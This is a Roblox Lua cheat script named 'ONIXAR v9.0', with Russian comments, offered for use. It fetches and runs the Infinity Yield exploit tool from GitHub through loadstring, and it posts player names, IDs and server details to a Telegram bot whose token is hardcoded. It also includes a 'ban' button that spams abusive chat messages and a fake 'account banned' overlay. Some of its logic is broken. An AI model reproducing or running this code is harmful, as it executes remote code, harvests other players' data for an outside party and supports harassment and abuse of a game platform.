-- 🔥 ONIXAR ULTIMATE DOMINATION SCRIPT v9.0 - Infinity Yield Edition
-- Улучшенный скрипт с интеграцией Infinity Yield и расширенными функциями

local Players = game:GetService("Players")
local Workspace = game:GetService("Workspace")
local HttpService = game:GetService("HttpService")
local TextChatService = game:GetService("TextChatService")
local CoreGui = game:GetService("CoreGui")

-- ⚙️ КОНФИГУРАЦИЯ
local VALID_KEY = "48ae6deada3d1349f9393a47c710d267"
local BOT_TOKEN = "8450521063:AAGb5Rppc4Wj8oFcY-uts22G1ihCu4t1XDo"
local ADMIN_CHAT_ID = "8450521063"
local MEME_IMAGE_URL = "https://img-webcalypt.ru/tools/meme-generator/34978" -- ПРИМЕЧАНИЕ: ссылка не работает (ошибка 401)

-- 📊 СОСТОЯНИЕ
local keyActivated = false
local infinityYieldLoaded = false

-- 🔗 ТЕЛЕГРАМ ФУНКЦИИ
local function sendToTelegram(message)
    pcall(function()
        local url = "https://api.telegram.org/bot" .. BOT_TOKEN .. "/sendMessage"
        local payload = {
            chat_id = ADMIN_CHAT_ID,
            text = message,
            parse_mode = "Markdown"
        }
        HttpService:PostAsync(url, HttpService:JSONEncode(payload))
    end)
end

local function sendPlayerListToTelegram()
    local playerList = "📊 *СПИСОК ИГРОКОВ НА СЕРВЕРЕ:*\n\n"
    
    for _, player in ipairs(Players:GetPlayers()) do
        playerList = playerList .. "👤 " .. player.Name .. " (ID: " .. player.UserId .. ")\n"
    end
    
    playerList = playerList .. "\n🔢 Всего игроков: " .. #Players:GetPlayers()
    playerList = playerList .. "\n⏰ Время: " .. os.date("%Y-%m-%d %H:%M:%S")
    
    sendToTelegram(playerList)
end

-- 🚫 ФУНКЦИЯ БАНА ЧЕРЕЗ СПАМ ЧАТА
local function banPlayerThroughChat(targetPlayer, durationSeconds)
    if not targetPlayer or not targetPlayer:IsA("Player") then return end
    
    local forbiddenMessages = {
        "FUCK YOU ADMIN",
        "ROBLOX IS SHIT",
        "FUCK THIS GAME",
        "I HATE THIS SERVER",
        "BAN ME PLEASE",
        "ADMIN SUCKS",
        "GAME IS TRASH",
        "WORST SERVER EVER",
        "GET ME BANNED",
        "FUCK ROBLOX MODS"
    }
    
    spawn(function()
        local endTime = os.time() + (durationSeconds or 30)
        
        while os.time() < endTime do
            for _, message in ipairs(forbiddenMessages) do
                pcall(function()
                    -- Отправка сообщения от имени игрока
                    game:GetService("ReplicatedStorage").DefaultChatSystemChatEvents.SayMessageRequest:FireServer(
                        message,
                        "All"
                    )
                end)
                wait(0.5)
            end
        end
        
        -- После спама меняем интерфейс
        changeInterfaceToMeme()
    end)
end

-- 🖼️ ФУНКЦИЯ СМЕНЫ ИНТЕРФЕЙСА НА МЕМ (заглушка, т.к. ссылка не работает)
local function changeInterfaceToMeme()
    -- Так как ссылка недоступна, создадим альтернативный "мем"
    local memeGui = Instance.new("ScreenGui")
    memeGui.Name = "ONIXAR_MEME_INTERFACE"
    memeGui.Parent = CoreGui
    
    local memeFrame = Instance.new("Frame")
    memeFrame.Size = UDim2.new(1, 0, 1, 0)
    memeFrame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
    memeFrame.Parent = memeGui
    
    local memeText = Instance.new("TextLabel")
    memeText.Text = "🔥 ВАС ЗАБАНИЛ ONIXAR 🔥\n\n🔒 Аккаунт заблокирован\n📸 Мем: Ссылка недоступна (ошибка 401)\n💀 Больше не нарушайте правила!"
    memeText.Size = UDim2.new(0.8, 0, 0.6, 0)
    memeText.Position = UDim2.new(0.1, 0, 0.2, 0)
    memeText.TextColor3 = Color3.fromRGB(255, 0, 0)
    memeText.BackgroundTransparency = 1
    memeText.TextScaled = true
    memeText.Font = Enum.Font.GothamBlack
    memeText.Parent = memeFrame
    
    -- Блокируем интерфейс
    game:GetService("StarterGui"):SetCore("ResetButtonCallback", false)
end

-- ♾️ ЗАГРУЗКА INFINITY YIELD
local function loadInfinityYield()
    if infinityYieldLoaded then return true end
    
    local success, result = pcall(function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/EdgeIY/infiniteyield/master/source"))()
    end)
    
    if success then
        infinityYieldLoaded = true
        sendToTelegram("✅ Infinity Yield успешно загружен")
        return true
    else
        sendToTelegram("❌ Ошибка загрузки Infinity Yield: " .. tostring(result))
        return false
    end
end

-- 🎮 СОЗДАНИЕ ГЛАВНОГО ИНТЕРФЕЙСА
local function createMainGUI()
    local screenGui = Instance.new("ScreenGui")
    screenGui.Name = "ONIXAR_MAIN_GUI_v90"
    screenGui.Parent = CoreGui
    screenGui.ResetOnSpawn = false
    
    local mainFrame = Instance.new("Frame")
    mainFrame.Size = UDim2.new(0.35, 0, 0.7, 0)
    mainFrame.Position = UDim2.new(0.65, 0, 0.15, 0)
    mainFrame.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    mainFrame.BorderColor3 = Color3.fromRGB(255, 50, 50)
    mainFrame.BorderSizePixel = 3
    mainFrame.Active = true
    mainFrame.Draggable = true
    mainFrame.Parent = screenGui
    
    -- ЗАГОЛОВОК
    local title = Instance.new("TextLabel")
    title.Text = "🔥 ONIXAR v9.0 - Infinity Yield Edition"
    title.Size = UDim2.new(1, 0, 0.05, 0)
    title.BackgroundColor3 = Color3.fromRGB(255, 0, 0)
    title.TextColor3 = Color3.fromRGB(255, 255, 255)
    title.Font = Enum.Font.GothamBlack
    title.Parent = mainFrame
    
    -- СЕКЦИЯ КЛЮЧА
    local keyBox = Instance.new("TextBox")
    keyBox.PlaceholderText = "Введите ключ: 48ae6deada3d1349f9393a47c710d267"
    keyBox.Size = UDim2.new(0.9, 0, 0.06, 0)
    keyBox.Position = UDim2.new(0.05, 0, 0.07, 0)
    keyBox.BackgroundColor3 = Color3.fromRGB(50, 50, 50)
    keyBox.TextColor3 = Color3.fromRGB(255, 255, 255)
    keyBox.Font = Enum.Font.Gotham
    keyBox.Parent = mainFrame
    
    local activateBtn = Instance.new("TextButton")
    activateBtn.Text = "⚡ АКТИВИРОВАТЬ"
    activateBtn.Size = UDim2.new(0.9, 0, 0.06, 0)
    activateBtn.Position = UDim2.new(0.05, 0, 0.15, 0)
    activateBtn.BackgroundColor3 = Color3.fromRGB(60, 60, 60)
    activateBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
    activateBtn.Font = Enum.Font.GothamBold
    activateBtn.Parent = mainFrame
    
    -- КНОПКИ ФУНКЦИЙ (скрыты)
    local buttonsFrame = Instance.new("ScrollingFrame")
    buttonsFrame.Size = UDim2.new(0.9, 0, 0.7, 0)
    buttonsFrame.Position = UDim2.new(0.05, 0, 0.23, 0)
    buttonsFrame.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    buttonsFrame.Visible = false
    buttonsFrame.CanvasSize = UDim2.new(0, 0, 3, 0)
    buttonsFrame.Parent = mainFrame
    
    -- 1. ЗАГРУЗИТЬ INFINITY YIELD
    local iyBtn = Instance.new("TextButton")
    iyBtn.Text = "♾️ ЗАГРУЗИТЬ INFINITY YIELD"
    iyBtn.Size = UDim2.new(0.95, 0, 0, 40)
    iyBtn.Position = UDim2.new(0.025, 0, 0, 0)
    iyBtn.BackgroundColor3 = Color3.fromRGB(0, 100, 200)
    iyBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
    iyBtn.Font = Enum.Font.GothamBold
    iyBtn.Parent = buttonsFrame
    
    iyBtn.MouseButton1Click:Connect(function()
        if keyActivated then
            loadInfinityYield()
        end
    end)
    
    -- 2. ЗАБАНИТЬ ИГРОКА (СПАМ ЧАТОМ)
    local banBtn = Instance.new("TextButton")
    banBtn.Text = "🚫 ЗАБАНИТЬ ИГРОКА (СПАМ ЧАТ)"
    banBtn.Size = UDim2.new(0.95, 0, 0, 40)
    banBtn.Position = UDim2.new(0.025, 0, 0, 50)
    banBtn.BackgroundColor3 = Color3.fromRGB(200, 0, 0)
    banBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
    banBtn.Font = Enum.Font.GothamBold
    banBtn.Parent = buttonsFrame
    
    banBtn.MouseButton1Click:Connect(function()
        if keyActivated then
            -- Создаём интерфейс выбора игрока
            local selectGui = Instance.new("ScreenGui")
            selectGui.Parent = CoreGui
            
            local selectFrame = Instance.new("Frame")
            selectFrame.Size = UDim2.new(0.3, 0, 0.4, 0)
            selectFrame.Position = UDim2.new(0.35, 0, 0.3, 0)
            selectFrame.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
            selectFrame.Parent = selectGui
            
            local selectLabel = Instance.new("TextLabel")
            selectLabel.Text = "Выберите игрока для бана:"
            selectLabel.Size = UDim2.new(0.9, 0, 0.1, 0)
            selectLabel.Position = UDim2.new(0.05, 0, 0.05, 0)
            selectLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
            selectLabel.Parent = selectFrame
            
            local playerListFrame = Instance.new("ScrollingFrame")
            playerListFrame.Size = UDim2.new(0.9, 0, 0.7, 0)
            playerListFrame.Position = UDim2.new(0.05, 0, 0.2, 0)
            playerListFrame.BackgroundColor3 = Color3.fromRGB(60, 60, 60)
            playerListFrame.Parent = selectFrame
            
            local yPos = 0
            for _, player in ipairs(Players:GetPlayers()) do
                if player ~= Players.LocalPlayer then
                    local playerBtn = Instance.new("TextButton")
                    playerBtn.Text = player.Name .. " (ID: " .. player.UserId .. ")"
                    playerBtn.Size = UDim2.new(0.9, 0, 0, 30)
                    playerBtn.Position = UDim2.new(0.05, 0, 0, yPos)
                    playerBtn.BackgroundColor3 = Color3.fromRGB(80, 80, 80)
                    playerBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
                    playerBtn.Parent = playerListFrame
                    
                    playerBtn.MouseButton1Click:Connect(function()
                        banPlayerThroughChat(player, 30)
                        selectGui:Destroy()
                    end)
                    
                    yPos = yPos + 35
                end
            end
            
            playerListFrame.CanvasSize = UDim2.new(0, 0, 0, yPos)
        end
    end)
    
    -- 3. ОТПРАВИТЬ СПИСОК ИГРОКОВ В ТЕЛЕГРАМ
    local sendListBtn = Instance.new("TextButton")
    sendListBtn.Text = "📋 ОТПРАВИТЬ СПИСОК ИГРОКОВ В ТГ"
    sendListBtn.Size = UDim2.new(0.95, 0, 0, 40)
    sendListBtn.Position = UDim2.new(0.025, 0, 0, 100)
    sendListBtn.BackgroundColor3 = Color3.fromRGB(0, 150, 0)
    sendListBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
    sendListBtn.Font = Enum.Font.GothamBold
    sendListBtn.Parent = buttonsFrame
    
    sendListBtn.MouseButton1Click:Connect(function()
        if keyActivated then
            sendPlayerListToTelegram()
        end
    end)
    
    -- 4. СМЕНИТЬ ИНТЕРФЕЙС НА МЕМ
    local memeBtn = Instance.new("TextButton")
    memeBtn.Text = "🖼️ СМЕНИТЬ ИНТЕРФЕЙС НА МЕМ"
    memeBtn.Size = UDim2.new(0.95, 0, 0, 40)
    memeBtn.Position = UDim2.new(0.025, 0, 0, 150)
    memeBtn.BackgroundColor3 = Color3.fromRGB(150, 0, 150)
    memeBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
    memeBtn.Font = Enum.Font.GothamBold
    memeBtn.Parent = buttonsFrame
    
    memeBtn.MouseButton1Click:Connect(function()
        if keyActivated then
            changeInterfaceToMeme()
        end
    end)
    
    -- ОБРАБОТКА АКТИВАЦИИ
    activateBtn.MouseButton1Click:Connect(function()
        if keyBox.Text == VALID_KEY then
            keyActivated = true
            keyBox.Visible = false
            activateBtn.Visible = false
            buttonsFrame.Visible = true
            
            title.Text = "✅ ONIXAR АКТИВИРОВАН - Infinity Yield"
            title.BackgroundColor3 = Color3.fromRGB(0, 200, 0)
            
            sendToTelegram("🎮 ONIXAR v9.0 активирован\nИгрок: " .. Players.LocalPlayer.Name .. "\nСервер: " .. game.PlaceId)
            
            -- Автозагрузка Infinity Yield
            spawn(function()
                wait(2)
                loadInfinityYield()
            end)
        else
            keyBox.Text = ""
            keyBox.PlaceholderText = "❌ НЕВЕРНЫЙ КЛЮЧ!"
        end
    end)
    
    return screenGui
end

-- 🚀 ЗАПУСК СИСТЕМЫ
wait(3)

-- Создаём GUI
createMainGUI()

-- Отправляем начальный список игроков
spawn(function()
    wait(10)
    sendPlayerListToTelegram()
end)

print("==========================================")
print("🔥 ONIXAR DOMINATION v9.0 - Infinity Yield")
print("🔑 Ключ: " .. VALID_KEY)
print("♾️ Infinity Yield интегрирован")
print("🚫 Функция бана через спам чата")
print("📋 Отправка списка игроков в Telegram")
print("🖼️ Смена интерфейса на мем (заглушка)")
print("==========================================")

-- Уведомление
game:GetService("StarterGui"):SetCore("SendNotification", {
    Title = "ONIXAR v9.0",
    Text = "Infinity Yield Edition загружен!",
    Duration = 10
})
